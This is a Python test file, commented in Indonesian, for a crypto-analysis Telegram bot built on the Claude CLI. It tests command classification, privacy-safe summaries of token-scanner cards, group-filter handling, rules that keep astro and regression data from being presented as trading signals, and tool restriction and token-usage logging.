    assert "naik 8,4%" in baru and "naik 50,0%" in baru
    assert len(sisa) == 1 and "200" in sisa[0]


# ---- pemindai token baru (20 Sep 2026) ----------------------------------------------------
# Diminta user setelah melihat bot pemindai token milik temannya. Jalurnya SENGAJA tidak
# lewat model: kartunya disusun kode dari angka GeckoTerminal + GoPlus, jadi tidak ada yang
# bisa dikarang dan tidak ada biaya model untuk pertanyaan yang jawabannya murni data.

@pytest.mark.parametrize("teks", [
    "token baru", "token baru bsc", "scan token baru", "cek token baru di bsc",
    "TOKEN BARU BSC", "/tokenbaru", "pool baru bsc", "token yang baru launch",
])
def test_perintah_token_baru_dikenali(teks):
    assert bot.classify(teks) == "tokenbaru", teks


@pytest.mark.parametrize("teks", [
    "analisa token baru apa yang bagus menurutmu",   # minta PENDAPAT, bukan daftar
    "apakah aero token baru?",                        # pertanyaan tentang satu koin
    "analisa aero", "carikan koin narasi yang menarik", "menurutmu btc gimana",
])
def test_bukan_perintah_token_baru(teks):
    assert bot.classify(teks) != "tokenbaru", teks


def test_jalur_token_baru_tidak_memanggil_model():
    """Pertanyaannya murni data. Memanggil model di sini hanya menambah biaya, menambah
    latensi, dan membuka pintu karangan untuk angka yang sudah pasti."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('if kind == "tokenbaru":')
    j = src.index("timeout = int(os.environ", i)
    blok = src[i:j]
    assert "run_claude" not in blok, "jalur token baru tidak boleh memanggil model"
    assert "tokenbaru.py" in blok and "send_message" in blok
    assert "simpan_riwayat" in blok, "balasannya tetap masuk riwayat percakapan"


@pytest.mark.parametrize("teks,chain", [
    ("token baru", "bsc"), ("token baru bsc", "bsc"), ("token baru bnb", "bsc"),
    ("token baru base", "base"), ("token baru solana", "solana"),
    ("token baru sol", "solana"), ("cek token baru di base", "base"),
    ("/tokenbaru solana", "solana"),
])
def test_chain_token_baru_dibaca_dari_pesan(teks, chain):
    assert bot.classify(teks) == "tokenbaru", teks
    assert bot.chain_token_baru(teks) == chain, teks


def test_chain_tak_didukung_tidak_diam_diam_jadi_bsc():
    """"token baru arbitrum" dijawab dengan daftar BSC = jawaban yang salah tanpa tanda.
    Lebih baik ditolak dengan menyebut pilihannya."""
    assert bot.classify("token baru arbitrum") != "tokenbaru"


def test_jalur_token_baru_mengirim_chain_ke_script():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('if kind == "tokenbaru":')
    blok = src[i:src.index("timeout = int(os.environ", i)]
    assert "chain_token_baru(text)" in blok and '"--chain"' in blok


def test_ringkasan_token_baru_lolos_penyaring_privasi():
    """Kartu pemindai memuat alamat kontrak, jadi penyaring privasi menolak menyimpannya
    (benar: repo ini publik). Akibatnya giliran berikutnya kehilangan konteks — "yang
    pertama tadi apa?" jadi tidak bisa dijawab. Yang disimpan karena itu RINGKASANNYA,
    tanpa satu pun alamat. Terlihat di run 35492688954."""
    sys.path.insert(0, os.path.join(AKAR, "cloud"))
    from memori import masalah_privasi
    kartu = ("🆕 2 token terbaru di SOLANA (likuiditas ≥ $5.00 rb)\n\n"
             "⚠️ Pigeon — HATI-HATI\nCA: 2oYchSWCXvbi5W6vPaJD3hgpqrLrU8TdQ8hPLJhAUavz\n"
             "Harga $0,00004196 · FDV $41.96 rb\n\n────\n\n"
             "🛑 GNS — BAHAYA\nCA: DwpFAwADLZWv9pAdbFQWRqsrotN8qt5FfkVjrf7nMKAB\n"
             "Harga $0,000009667")
    assert masalah_privasi(kartu), "prasyarat: kartu aslinya memang tertahan penyaring"
    ringkas = bot.ringkas_token_baru(kartu, "solana")
    assert not masalah_privasi(ringkas), ringkas
    assert "Pigeon" in ringkas and "HATI-HATI" in ringkas
    assert "GNS" in ringkas and "BAHAYA" in ringkas
    assert "solana" in ringkas.lower()
    # Harus JELAS bahwa ini ringkasan, bukan yang dikirim apa adanya.
    assert "ringkas" in ringkas.lower() or "alamat" in ringkas.lower()


def test_jalur_token_baru_menyimpan_ringkasan_bukan_kartu():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('if kind == "tokenbaru":')
    blok = src[i:src.index("timeout = int(os.environ", i)]
    assert "simpan_riwayat(chat_id, text, ringkas_token_baru(" in blok
    assert "send_message(token, chat_id, isi)" in blok, "yang DIKIRIM tetap kartu penuh"


@pytest.mark.parametrize("teks,chain", [
    # Ditemukan dari pemakaian NYATA (run 35554570042): "di jaringan solana" jatuh ke jalur
    # obrolan, lalu "solana" dibaca sebagai koin SOL — bot menjawab analisa SOL, bukan daftar
    # token baru. Kata penghubung seperti ini wajar ditulis orang dan harus ikut dikenali.
    ("token baru di jaringan solana", "solana"),
    ("token baru jaringan solana", "solana"),
    ("token baru di chain base", "base"),
    ("token baru network bsc", "bsc"),
    ("token baru di rantai bsc", "bsc"),
    ("cek token baru di jaringan base", "base"),
])
def test_kata_penghubung_chain_ikut_dikenali(teks, chain):
    assert bot.classify(teks) == "tokenbaru", teks
    assert bot.chain_token_baru(teks) == chain, teks


@pytest.mark.parametrize("teks,chain", [
    ("token baru pada jaringan solana", "solana"),
    ("token baru untuk chain base", "base"),
    ("token baru di blockchain bsc", "bsc"),
    ("token baru on solana", "solana"),
    ("koin baru di jaringan base", "base"),
    ("pool baru pada rantai bsc", "bsc"),
])
def test_variasi_kalimat_chain_tetap_ke_pemindai(teks, chain):
    """Menambal satu kata per satu kata tidak akan selesai. Yang penting: kalimat yang jelas
    meminta DAFTAR token baru di sebuah chain tidak boleh jatuh ke jalur obrolan, karena di
    sana nama chain-nya dibaca sebagai koin (run 35554570042: "solana" -> analisa SOL)."""
    assert bot.classify(teks) == "tokenbaru", teks
    assert bot.chain_token_baru(teks) == chain, teks


@pytest.mark.parametrize("teks", [
    "menurutmu token baru di solana bagus tidak",   # minta PENDAPAT
    "analisa token baru apa yang bagus menurutmu",
    "apakah aero token baru?",
    "analisa solana",
])
def test_toleransi_tidak_menelan_pertanyaan_pendapat(teks):
    assert bot.classify(teks) != "tokenbaru", teks


# ---- penyaring kategori yang kosong (21 Sep 2026) ------------------------------------------
# nama_untuk() mengembalikan [] untuk kategori yang TIDAK ada di TELEGRAM_GRUP, dan
# kumpulkan() memeriksanya dengan `if saring_nama:` — daftar kosong itu falsy, jadi
# penyaringnya mati dan SELURUH grup terbaca, termasuk grup pribadi yang tidak pernah
# didaftarkan user. Komentar di nama_untuk() melarang persis ini; perilakunya tidak ikut.

class _DialogUji:
    def __init__(self, nama):
        self.name, self.is_group, self.is_channel, self.entity = nama, True, False, object()


class _KlienUji:
    def __init__(self, grup):
        self._g = grup

    def iter_dialogs(self):
        return [_DialogUji(n) for n in self._g]

    def iter_messages(self, d, limit=None, min_id=None):
        import datetime as _dt
        pesan = []
        for i in range(3):
            p = type("P", (), {})()
            p.message = f"kabar dari {d.name} nomor {i} yang cukup panjang untuk lolos saringan"
            p.id = i + 1
            p.date = _dt.datetime.now(_dt.timezone.utc) - _dt.timedelta(minutes=i + 1)
            pesan.append(p)
        return pesan

    def disconnect(self):
        pass


_GRUP_UJI = ["Watcher Guru", "Grup Pribadi Keluarga", "AroFX Signals"]


def test_kategori_kosong_tidak_membaca_grup_apa_pun():
    jejak = {}
    hasil = _tg.kumpulkan(jam=24, saring_nama=[], k=_KlienUji(_GRUP_UJI), jejak=jejak)
    assert hasil == [], f"grup terbaca padahal tak ada yang diizinkan: {hasil}"
    assert jejak.get("grup_cocok") == 0


def test_tanpa_penyaring_memang_membaca_semua():
    """None = sengaja tanpa penyaringan (TELEGRAM_GRUP tidak diset). Itu beda dari daftar
    kosong, dan bedanya harus tetap ada."""
    hasil = _tg.kumpulkan(jam=24, saring_nama=None, k=_KlienUji(_GRUP_UJI), jejak={})
    assert sorted({h[0] for h in hasil}) == sorted(_GRUP_UJI)


def test_penyaring_biasa_hanya_membaca_yang_cocok():
    hasil = _tg.kumpulkan(jam=24, saring_nama=["Watcher"], k=_KlienUji(_GRUP_UJI), jejak={})
    assert sorted({h[0] for h in hasil}) == ["Watcher Guru"]


def test_kategori_tak_dikenal_dijelaskan_bukan_didiamkan(monkeypatch, capsys):
    """Membaca nol grup diam-diam terbaca sebagai "tidak ada kabar baru" — padahal
    sebabnya kategori yang diminta tidak ada di TELEGRAM_GRUP."""
    monkeypatch.setenv("TELEGRAM_GRUP", '{"crypto": ["Watcher"], "forex": ["AroFX"]}')
    pesan = _tg.pesan_kategori_kosong(["kerja"])
    assert "kerja" in pesan and "crypto" in pesan and "forex" in pesan
    assert _tg.pesan_kategori_kosong(["crypto"]) is None


# ---- perintah cari alamat dompet (22 Sep 2026) --------------------------------------------

@pytest.mark.parametrize("teks,fragmen", [
    ("cari wallet f977", "f977"),
    ("cari alamat 0xf977", "0xf977"),
    ("cari wallet address binance 8", "binance 8"),
    ("cari dompet bitfinex", "bitfinex"),
    ("/cariwallet f977814", "f977814"),
    ("cari wallet yang ada f977 nya", "f977"),
])
def test_perintah_cari_wallet_dikenali(teks, fragmen):
    assert bot.classify(teks) == "cariwallet", teks
    assert bot.fragmen_wallet(teks) == fragmen, teks


@pytest.mark.parametrize("teks", [
    "analisa wallet 0xf977814e90da44bfa03b6295a0616a897441acec",  # minta ANALISA isi dompet
    "cek dompet 0xf977814e90da44bfa03b6295a0616a897441acec",
    "menurutmu wallet itu punya siapa",
    "analisa aero",
])
def test_bukan_perintah_cari_wallet(teks):
    assert bot.classify(teks) != "cariwallet", teks


def test_jalur_cari_wallet_tanpa_model():
    """Pencarian di daftar alamat itu pekerjaan kode. Model hanya menambah biaya dan
    membuka pintu alamat karangan — dan alamat karangan bisa membuat user mengirim dana
    ke tempat yang salah."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('if kind == "cariwallet":')
    blok = src[i:src.index("timeout = int(os.environ", i)]
    assert "run_claude" not in blok
    assert "cariwallet.py" in blok and "send_message" in blok


@pytest.mark.parametrize("teks,frag,token", [
    ("cari wallet 0xda...09d9 di LEVERA", "0xda...09d9", "levera"),
    ("cari alamat 0xda...09d9 pada token levera", "0xda...09d9", "levera"),
    ("cari dompet da...09d9 di levera markets", "da...09d9", "levera markets"),
    ("cari wallet f977", "f977", None),
])
def test_konteks_token_dibaca_dari_perintah(teks, frag, token):
    assert bot.classify(teks) == "cariwallet", teks
    assert bot.konteks_wallet(teks) == (frag, token), teks


# ------------------------- regresi log BTC: chart 2014 ditanam BERSAMA ujiannya (24 Sep 2026)

def test_blok_regresi_log_menyala_dan_tidak_bocor():
    for pesan in ("btc sekarang di bawah garis regresi log, berarti murah?",
                  "gimana menurutmu rainbow chart bitcoin",
                  "apakah power law btc masih berlaku",
                  "nilai wajar btc berapa sekarang"):
        assert "gagal di luar sampelnya" in bot.build_chat_prompt(pesan), pesan
    for pesan in ("btc gimana menurutmu", "analisa sol", "halo"):
        assert "gagal di luar sampelnya" not in bot.build_chat_prompt(pesan), pesan


def test_blok_regresi_log_membawa_angka_ujiannya():
    """Tanpa angka, model menjawab dari ingatan — dan chart populer ini diingat orang
    sebagai 'model yang terbukti'. Angka ujiannya yang membuatnya tidak bisa begitu."""
    p = bot.build_chat_prompt("regresi log btc gimana")
    for angka in ("53 dari 4.340", "1.244 hari", "meleset 10 hari", "0,998", "58%"):
        assert angka in p, angka
    # Ramalan jitu harus selalu disebut bersama yang meleset.
    assert "Sebut\nkeduanya bersama" in p or "keduanya bersama" in p
    # Jebakan bacaan chart-nya sendiri.
    assert "KELIPATAN × 100" in p


def test_regresi_log_masuk_brief_btc_saja():
    """Dijalankan KODE di brief BTC — model di tahap sintesis tidak punya shell. Harga
    acuannya dari brief yang sama, supaya dua 'harga hari ini' tidak bertabrakan."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def data_mentah_crypto(")
    blok = src[i:src.index("\ndef ", i + 10)]
    j = blok.index("logregresi.py")
    sebelum = blok[max(0, j - 400):j]
    assert 'if t == "BTC":' in sebelum, "regresi log hanya untuk BTC"
    assert "--harga" in blok[j:j + 300] and "pasar_koin" in blok[j:j + 300]


def test_aturan_analisa_melarang_regresi_jadi_target():
    a = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    i = a.index("## Regresi log BTC")
    bagian = a[i:i + 2500]
    for wajib in ("BUKAN target", "nilai wajar", "SUDAH GAGAL", "mengalahkan PROYEKSI",
                  "bawaan rumus", "jangan menyebut regresi log sama sekali"):
        assert wajib in bagian, wajib


def test_acuan_regresi_log_mencatat_koreksi_bacaannya():
    """Koreksi yang ditemukan saat membaca chart tidak boleh hilang diam-diam: dua di
    antaranya (hari nol dan arti persennya) mengubah seluruh angka turunannya."""
    d = open(os.path.join(AKAR, "cloud", "data", "regresi_log_btc.md"),
             encoding="utf-8").read()
    assert "9 Jan 2009" in d and "6–9 hari" in d
    assert "KELIPATAN × 100" in d and "+162%" in d
    assert "a = 4,10" in d, "kepekaan terhadap titik AWAL data harus tercatat"
    assert "53 dari 4.340" in d and "1.244" in d


# ------------------------- astro-trading di SETIAP analisa (24 Sep 2026)

def _blok_fungsi(nama):
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index(f"def {nama}(")
    return src[i:src.index("\ndef ", i + 10)]


def test_waktu_astro_di_setiap_analisa_crypto():
    """Permintaan user: tanpa kata kunci, di setiap analisa — bukan hanya BTC."""
    blok = _blok_fungsi("data_mentah_crypto")
    baris = [b for b in blok.splitlines() if "WAKTU ASTRO" in b]
    assert baris, "blok waktu astro hilang dari analisa crypto"
    # Indentasi tingkat fungsi = tidak terkurung di dalam `if t == "BTC":`.
    assert baris[0].startswith("    tugas.append") and not baris[0].startswith("        ")


def test_waktu_astro_di_setiap_analisa_pasar_bukan_hanya_saham():
    """Baris earnings ada di dalam `if jenis == "saham"` — dipasang di sana, emas dan forex
    tidak akan pernah menerima kalendernya."""
    blok = _blok_fungsi("data_mentah_pasar")
    i = blok.index("WAKTU ASTRO")
    assert i < blok.index('if jenis == "saham":'), "harus di daftar tugas dasar"


def test_aturan_waktu_melarang_astro_jadi_sinyal():
    a_md = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    i = a_md.index("## WAKTU — kalender astro")
    bagian = a_md[i:i + 3000]
    for wajib in ("titik balik", "proyeksi.py", "60%", "47,6%", "jangan mengarang tanggal"):
        assert wajib in bagian, wajib
    assert "📐 STRUKTUR" in a_md and "Waktu    :" in a_md


def test_acuan_astro_trading_mencatat_ujiannya():
    d = open(os.path.join(AKAR, "cloud", "data", "astro_trading.md"), encoding="utf-8").read()
    for angka in ("47,6%", "74,2%", "65,4%", "51,7%", "51,4%", "p = 0,25", "p = 0,73"):
        assert angka in d, angka
    # Lisensi: alasan kodenya tidak disalin harus tercatat.
    assert "AGPL-3.0" in d and "tidak ada" in d



def test_minor_swing_masuk_brief_btc_saja():
    """Satuan pip $10 hanya berlaku untuk BTC — dijalankan untuk koin lain, levelnya
    tidak bermakna."""
    blok = _blok_fungsi("data_mentah_crypto")
    j = blok.index("swing.py")
    assert 'if t == "BTC":' in blok[max(0, j - 900):j]
    baris = [b for b in blok.splitlines() if "MINOR SWING" in b and "tugas.append" in b]
    assert baris and baris[0].startswith("        "), "harus di dalam cabang BTC"


def test_aturan_minor_swing_membawa_kerugiannya():
    a_md = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    i = a_md.index("**MINOR SWING (khusus BTC).**")
    bagian = a_md[i:i + 900]
    for wajib in ("47,4%", "RUGI", "Dilarang", "short"):
        assert wajib in bagian, wajib


def test_acuan_minor_swing_mencatat_versi_berbiasnya():
    """Koreksi yang ditemukan tidak boleh hilang diam-diam — versi berbias (60,3%) harus
    tetap tercatat sebagai peringatan, bukan dihapus."""
    d = open(os.path.join(AKAR, "cloud", "data", "minor_swing.md"), encoding="utf-8").read()
    for wajib in ("60,3%", "BERBIAS", "47,4%", "−0,143R", "1 pip = $10", "35993653964"):
        assert wajib in d, wajib


def test_pola_masuk_setiap_analisa_crypto():
    blok = _blok_fungsi("data_mentah_crypto")
    baris = [b for b in blok.splitlines() if "POLA (pola.py)" in b]
    assert baris and baris[0].startswith("    tugas.append")


def test_aturan_pola_melarang_menaikkan_peluang():
    a_md = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    i = a_md.index("**POLA.**")
    bagian = a_md[i:i + 1200]
    for wajib in ("DILARANG dinaikkan", "67,1% vs 67,0%", "98.000/127.000", "JANGAN dinamai"):
        assert wajib in bagian, wajib


def test_acuan_pola_mencatat_reproduksi_dan_potongan_periode():
    d = open(os.path.join(AKAR, "cloud", "data", "pola_btc.md"), encoding="utf-8").read()
    for wajib in ("$82.833", "83.000", "94,1%", "67,1%", "0,99"):
        assert wajib in d, wajib



def test_panggilan_eksternal_masuk_brief_btc():
    blok = _blok_fungsi("data_mentah_crypto")
    j = blok.index("panggilan.py")
    assert 'if t == "BTC":' in blok[max(0, j - 1500):j]


def test_aturan_panggilan_terbuka_bukan_ramalan_kita():
    a_md = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    i = a_md.index("**PANGGILAN EKSTERNAL (khusus BTC).**")
    assert "TERBUKA belum terbukti" in a_md[i:i + 800]


# ------------------------- mode KESIMPULAN: blok posisi hanya kalau diminta (25 Sep 2026)
# Run 36082987766: foto + "bagaimana menurutmu?" dijawab dengan zona entry & "kamu sudah
# pegang BTC, atau mau masuk?". User tidak memintanya.

@pytest.mark.parametrize("teks,posisi", [
    ("bagaimana menurutmu?", False),            # caption persis dari run 36082987766
    ("apakah klaim ini masuk akal?", False),    # "masuk akal" bukan "masuk" posisi
    ("apa pendapatmu soal chart ini", False),
    ("btc bakal turun ga?", False),
    ("", False),
    ("kalau saya masuk di 84k gimana?", True),
    ("worth buy ga?", True),
    ("layak akumulasi?", True),
    ("sudah pegang btc, tahan atau jual?", True),
    ("sebaiknya gimana ya", True),
])
def test_mode_kesimpulan_dari_kata_user(teks, posisi):
    assert bot.minta_keputusan(teks) is posisi, teks


def test_foto_tanpa_permintaan_posisi_dilarang_menulis_blok_posisi():
    p = bot.build_photo_prompt("bagaimana menurutmu?", "/tmp/x.jpg")
    ekor = p[-900:]
    assert "MODE KESIMPULAN (ditetapkan kode): JAWABAN" in ekor
    assert "DILARANG menulis baris" in ekor and "sudah pegang / mau masuk" in ekor


def test_foto_dengan_permintaan_posisi_boleh_blok_posisi():
    p = bot.build_photo_prompt("worth entry di sini?", "/tmp/x.jpg")
    assert "MODE KESIMPULAN (ditetapkan kode): POSISI" in p[-400:]


def test_chat_membawa_mode_kesimpulan_di_akhir():
    assert "MODE KESIMPULAN (ditetapkan kode): JAWABAN" in bot.build_chat_prompt("menurutmu btc gimana?")[-900:]
    assert "MODE KESIMPULAN (ditetapkan kode): POSISI" in bot.build_chat_prompt("btc layak dibeli sekarang?")[-400:]


def test_prompt_tidak_lagi_mewajibkan_blok_posisi_tanpa_syarat():
    foto = open(os.path.join(AKAR, "cloud", "prompts", "foto.md"), encoding="utf-8").read()
    chat = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "TUTUP dengan kesimpulan posisi spot yang TEGAS** (sebelum disclaimer), asalkan" not in foto
    assert "tetap dipertahankan, jangan dihapus" not in chat
    assert "MODE KESIMPULAN" in foto and "MODE KESIMPULAN" in chat


def test_foto_menerima_struktur_dan_kalender_astro():
    """Jalur foto tidak punya brief; tanpa ini jawaban foto tak pernah memuat STRUKTUR."""
    p = bot.build_photo_prompt("bagaimana menurutmu?", "/tmp/x.jpg")
    assert "KALENDER WAKTU ASTRO" in p and "STATUS BUKTI" in p
    foto = open(os.path.join(AKAR, "cloud", "prompts", "foto.md"), encoding="utf-8").read()
    for wajib in ("📐 STRUKTUR", "cloud/pola.py", "cloud/swing.py", "cloud/panggilan.py"):
        assert wajib in foto, wajib


# ------------------------- screening narasi cara mentor #2 (27 Sep 2026)

def test_mode_narasi_menerima_screening_dari_kode():
    """Peta narasi disiapkan KODE (rotasi.py) sebelum model mulai — bukan diserahkan ke
    kepatuhan model untuk menjalankannya."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('elif kind == "narasi":')
    blok = src[i:i + 2500]
    assert "cloud/rotasi.py" in blok and "build_narasi_prompt(text, screening)" in blok
    p = bot.build_narasi_prompt("narasi apa yang lagi jalan", "SCREENING NARASI UJI")
    assert "DATA SCREENING NARASI" in p and "SCREENING NARASI UJI" in p


def test_aturan_narasi_mentor2_membawa_status_buktinya():
    n = open(os.path.join(AKAR, "cloud", "prompts", "narasi.md"), encoding="utf-8").read()
    i = n.index("# CARA MENTOR #2")
    bagian = n[i:i + 3000]
    for wajib in ("HIPOTESIS", "TIDAK terbukti", "p=0,26", "JANGAN menambahkannya kembali",
                  "EKOSISTEMNYA", "charting", "--kategori"):
        assert wajib in bagian, wajib


# ------------------------- pengenal screening narasi diperluas (27 Sep 2026)
# Diukur dulu: 13 dari 22 kalimat nyata terlewat ke mode ngobrol.

@pytest.mark.parametrize("teks", [
    "narasi apa yang lagi jalan", "naratif apa yang lagi naik", "narrative apa yang lagi hot",
    "narasinya lagi ke mana", "sektornya lagi ke mana", "sektor apa yang lagi naik",
    "kategori apa yang lagi menguat", "kategori mana yang lagi pump", "rotasi narasi",
    "rotasi altcoin sekarang ke mana", "chain apa yang lagi perform",
    "ekosistem apa yang lagi naik", "ekosistem solana ada koin apa yang menarik",
    "koin di ekosistem sui yang bagus apa", "altcoin apa yang lagi jalan",
    "koin apa yang lagi naik", "koin apa yang bakal naik berikutnya",
    "big cap apa yang lagi perform", "what narrative is hot right now",
    "which sector is pumping",
])
def test_ungkapan_screening_narasi_dikenali(teks):
    assert bot.classify(teks) == "narasi", teks


@pytest.mark.parametrize("teks", [
    "halo", "analisa btc", "analisa sol", "harga eth berapa", "analisis sektor ai",
    "perkembangan industri ai minggu ini", "kenapa btc naik", "menurutmu btc gimana",
    "koin apa saja yang di-hold blackrock", "token baru solana",
    "cari wallet 0xda...09d9 di levera",
    # Grup Telegram juga punya "kategori": itu riset grup, bukan screening narasi.
    "carikan info dari telegram kategori crypto yang lagi naik",
    "btc naik ga minggu ini",
])
def test_bukan_screening_narasi(teks):
    assert bot.classify(teks) != "narasi", teks


def test_skor_naratif_satu_koin_tetap_ke_jalur_ngobrol():
    """Kata 'naratif' kini dikenali — tapi 'skor naratif ONDO' menilai SATU koin (jalur
    ngobrol + naratif.py), bukan screening narasi umum."""
    assert bot.classify("skor naratif ONDO gimana?") == "chat"
    assert bot.classify("naratif apa yang lagi naik") == "narasi"


# ------------------------- pemakaian token terukur (27 Sep 2026)

def _stream(*ev):
    import json as _j
    return "\n".join(_j.dumps(e) for e in ev)


def test_stream_json_jawaban_dan_pemakaian_tercatat(capsys):
    """Sampai 27 Sep 2026 pemakaian token tidak pernah tercatat — 'hemat' cuma tebakan."""
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"

    class _R:
        def __init__(self, rc, out, err=""):
            self.returncode, self.stdout, self.stderr = rc, out, err

    keluar = _stream(
        {"type": "system", "subtype": "init"},
        {"type": "assistant", "message": {"content": [{"type": "text", "text": "cek data dulu"}]}},
        {"type": "result", "subtype": "success", "result": "JAWABAN AKHIR", "num_turns": 7,
         "total_cost_usd": 0.1234, "duration_ms": 41000,
         "usage": {"input_tokens": 1200, "cache_read_input_tokens": 90000,
                   "cache_creation_input_tokens": 15000, "output_tokens": 2500}})
    try:
        _sp.run = lambda cmd, **k: _R(0, keluar)
        out, err = bot.run_claude("x", 10, 30, model="claude-sonnet-5")
        assert (out, err) == ("JAWABAN AKHIR", None)
        log = capsys.readouterr().err
        for wajib in ("[token]", "putaran=7/30", "cache_baca=90000", "keluar=2500",
                      "model=claude-sonnet-5"):
            assert wajib in log, wajib
    finally:
        _sh.which, _sp.run = which_asli, run_asli


def test_stream_json_putaran_habis_tetap_menyelamatkan_jawaban():
    """Mode `json` biasa akan menghilangkan teks setengah jadi; stream-json tidak."""
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"

    class _R:
        def __init__(self, rc, out, err=""):
            self.returncode, self.stdout, self.stderr = rc, out, err

    keluar = _stream(
        {"type": "assistant", "message": {"content": [{"type": "text",
                                                       "text": "LIT naik 34% hari ini. " * 20}]}},
        {"type": "result", "subtype": "error_max_turns", "num_turns": 8, "usage": {}})
    try:
        _sp.run = lambda cmd, **k: _R(1, keluar)
        out, err = bot.run_claude("x", 10, 8)
        assert err is None and out.startswith("LIT naik 34%") and "terpotong" in out
    finally:
        _sh.which, _sp.run = which_asli, run_asli


def test_log_token_mencatat_alat_tanpa_argumen(capsys):
    """Tiap alat = satu putaran tambahan; log menunjukkan alat mana & seberapa besar hasilnya.
    Repo publik: argumen Bash (bisa berisi potongan alamat wallet) TIDAK boleh ikut."""
    keluar = _stream(
        {"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": "a1", "name": "Bash",
             "input": {"command": "python cloud/cariwallet.py 0xAbCd1234 --chain bsc"}},
            {"type": "tool_use", "id": "a2", "name": "mcp__coinmarketcap__fearAndGreedLatest",
             "input": {}}]}},
        {"type": "user", "message": {"content": [
            {"type": "tool_result", "tool_use_id": "a1", "content": "x" * 5000},
            {"type": "tool_result", "tool_use_id": "a2", "content": "y" * 40}]}},
        {"type": "result", "subtype": "success", "result": "OK", "num_turns": 3, "usage": {}})
    teks, hasil = bot._urai_keluaran(keluar)
    assert teks == "OK"
    bot._catat_pemakaian(hasil, "m", 10)
    log = capsys.readouterr().err
    assert "Bash:cariwallet.py(5,002 kar)" in log
    assert "coinmarketcap__fearAndGreedLatest" in log
    assert "0xAbCd" not in log and "bsc" not in log


def _perintah_untuk(**kw):
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"
    tangkap = {}

    class _R:
        returncode, stdout, stderr = 0, "jawaban", ""

    def _run(cmd, **k):
        tangkap["cmd"], tangkap["input"] = cmd, k.get("input")
        return _R()
    try:
        _sp.run = _run
        bot.run_claude("x", 10, 5, **kw)
    finally:
        _sh.which, _sp.run = which_asli, run_asli
    cmd = tangkap["cmd"]
    _perintah_untuk.masuk = tangkap["input"]     # prompt dikirim lewat stdin
    return cmd[cmd.index("--tools") + 1], cmd


def test_tools_membatasi_alat_bawaan_sungguhan():
    """--allowedTools tidak membatasi apa pun di bawah --dangerously-skip-permissions
    (diuji 30 Sep 2026: Bash/Edit/Write/Task tetap tersedia). --tools yang membatasi."""
    assert _perintah_untuk(with_tools=False)[0] == ""                  # sintesis: tanpa alat
    web = _perintah_untuk(tools_override=bot.TOOLS_WEB)[0].split(",")
    assert "Bash" not in web and {"WebSearch", "WebFetch", "ToolSearch"} <= set(web)
    assert not any(t.startswith("mcp__") for t in web)               # MCP lewat --mcp-config
    assert "Read" in _perintah_untuk(tools_override=bot.TOOLS_VISION)[0].split(",")
    assert "Bash" in _perintah_untuk(tools_override=bot.TOOLS_LONGGAR)[0].split(",")
    sosial, cmd = _perintah_untuk(tools_override=bot.TOOLS_SOSIAL)
    assert sosial == "WebSearch,WebFetch" and "--mcp-config" not in cmd


def test_log_toolsearch_menyebut_alat_yang_dimuat():
    """"ToolSearch(54 kar)" pernah disangka gagal menemukan MCP; ternyata memuat WebSearch."""
    keluar = _stream(
        {"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": "t1", "name": "ToolSearch", "input": {}}]}},
        {"type": "user", "message": {"content": [
            {"type": "tool_result", "tool_use_id": "t1",
             "content": [{"type": "tool_reference", "tool_name": "WebSearch"}]}]}},
        {"type": "result", "subtype": "success", "result": "OK", "usage": {}})
    _, hasil = bot._urai_keluaran(keluar)
    assert hasil["_alat"] == [("ToolSearch->WebSearch", 54)]


def test_pencari_berita_tanpa_mcp():
    """Tahap 1 hanya diminta WebSearch; MCP di situ = server menyala + putaran ToolSearch
    yang tidak dipakai (run 36706028898)."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    for pembuat in ("build_gather_prompt(coin)", "build_gather_pasar(simbol, jenis)"):
        i = src.index(f"run_claude({pembuat}")
        assert "tools_override=TOOLS_BERITA" in src[i:i + 250], pembuat
    assert "mcp__" not in bot.TOOLS_BERITA


def test_perintah_claude_memakai_stream_json():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def run_claude(")
    assert '"--output-format", "stream-json", "--verbose"' in src[i:i + 1500]


# ------------------------- hemat token tanpa mengurangi data (27 Sep 2026)

def test_bagian_khusus_btc_hanya_untuk_btc():
    """Datanya hanya ada di brief BTC; untuk koin lain bagian itu token yang dibayar sia-sia
    di setiap sintesis Opus."""
    btc = bot.build_synth_prompt("BTC", "BRIEF")
    sol = bot.build_synth_prompt("SOL", "BRIEF")
    assert "Regresi log BTC" in btc and "MINOR SWING (khusus BTC)" in btc
    assert "Regresi log BTC" not in sol and "MINOR SWING (khusus BTC)" not in sol
    assert "KHUSUS BTC -->" not in btc and "KHUSUS BTC -->" not in sol
    assert len(sol) < len(btc)
    # Aturan yang berlaku untuk SEMUA koin tetap ada.
    for umum in ("## WAKTU — kalender astro", "**POLA.**"):
        assert umum in sol, umum


def test_narasi_kondisi_pasar_disiapkan_kode():
    """Tiap panggilan alat = satu putaran yang membaca ulang seluruh konteks."""
